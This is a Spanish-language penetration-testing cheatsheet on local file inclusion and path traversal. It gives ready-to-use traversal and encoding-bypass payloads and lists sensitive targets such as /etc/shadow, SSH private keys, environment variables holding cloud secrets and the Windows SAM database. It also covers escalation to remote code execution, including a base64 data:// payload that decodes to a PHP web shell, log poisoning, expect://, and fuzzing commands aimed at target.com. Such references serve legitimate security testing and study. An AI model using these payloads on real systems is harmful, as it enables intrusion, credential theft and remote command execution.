
> [!abstract] Referencia Rápida
> 
> - **Niveles de traversal:** Probar siempre de 1 a 10 directorios hacia arriba.
>     
> - **Null byte (`%00`):** En PHP < 5.3, trunca extensiones forzadas (`.php`, `.png`).
>     
> - **Log poisoning:** Inyectar payload PHP en `User-Agent` o `Referer` y luego incluir el log vía LFI.
>     
> - **Variables de entorno:** `/proc/self/environ` suele contener credenciales de entorno o cloud.
>     
> - **Double encoding:** Usar `%252e%252e%252f` si el servidor normaliza la ruta antes de procesarla.
>     

### Payloads Básicos

Bash

```ls
# Unix
../../../../etc/passwd

# Windows
..\..\..\..\windows\win.ini

# Con Null Byte (PHP < 5.3)
../../../../etc/passwd%00.png

# Encodings
..%252f..%252f..%252fetc/passwd          # Double encoding
..%c0%af..%c0%af..%c0%afetc/passwd        # UTF-8 encoding

# Bypass de eliminación de ../
/....//....//....//etc/passwd
```

### Bypasses de Filtros

|**Técnica**|**Payload / Ejemplo**|**Notas**|
|---|---|---|
|**Doble punto eliminado**|`....//....//....//etc/passwd`|Si el servidor elimina `../` una sola vez.|
|**URL Encoding (`.`)**|`%2e%2e/%2e%2e/%2e%2e/etc/passwd`|Codifica los puntos.|
|**Mixed Encoding**|`.%2e/.%2e/.%2e/etc/passwd`|Combina texto plano con codificación.|
|**Backslash (Windows)**|`..%5c..%5c..%5cwindows%5cwin.ini`|Alternativa a la barra diagonal `/`.|
|**Path Absoluto**|`/etc/passwd`|Funciona si no existe un _base path_ forzado.|

### Archivos Sensibles

> [!example] Linux
> 
> - `/etc/passwd` — Lista de usuarios del sistema.
>     
> - `/etc/shadow` — Hashes de contraseñas (_requiere privilegios root_).
>     
> - `/proc/self/environ` — Variables de entorno (AWS keys, secrets, tokens).
>     
> - `/proc/self/cmdline` — Línea de comandos que ejecutó el proceso.
>     
> - `/home/user/.ssh/id_rsa` — Claves privadas SSH.
>     
> - `/home/user/.bash_history` — Historial de comandos del usuario.
>     
> - `/var/task/lambda_function.py` — Código fuente en AWS Lambda.
>     

> [!win] Windows
> 
> - `C:\Windows\System32\config\SAM` — Base de datos SAM.
>     
> - `C:\inetpub\wwwroot\web.config` — Configuración de aplicaciones IIS.
>     
> - `C:\Windows\System32\drivers\etc\hosts` — Archivo de hosts.
>     
> - `C:\inetpub\logs\LogFiles` — Logs de acceso e errores en IIS.
>     

### Escalación: LFI a RCE

**1. PHP Wrappers (Base64)**

Lectura de código fuente codificado para evitar ejecución local:

`php://filter/convert.base64-encode/resource=config.php`

**2. PHP Wrappers (Data)**

Inyección directa de código PHP codificado en Base64 (`<?php system($_GET["cmd"]);?>`):

`data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7Pz4=`

**3. PHP Expect**

Requiere que la extensión `expect` esté explícitamente habilitada:

`expect://id`

**4. Log Poisoning**

Inyectar código PHP en la cabecera `User-Agent` del request y luego incluir el log:

`/var/log/apache2/access.log`

**5. Bruteforce FD (`/proc/self/fd/`)**

Los descriptores de archivos abiertos pueden contener archivos temporales con código ejecutable:

`/proc/self/fd/5`

### Herramientas

- **dotdotpwn** — Fuzzer de path traversal multimodal:
    
    `dotdotpwn -m http -h target.com -x 8080 -f /etc/passwd`
    
- **ffuf** — Fuzzing rápido de parámetros LFI:
    
    `ffuf -u "[https://target.com/download?file=FUZZ](https://target.com/download?file=FUZZ)" -w lfi-payloads.txt -mc 200`
    
- **LFISuite** — Suite automatizada para explotación LFI y RCE:
    
    `python3 lfisuite.py`
    
- **Relacionado:** `#cheatsheet` `#web-security` `#lfi` `#path-traversal`
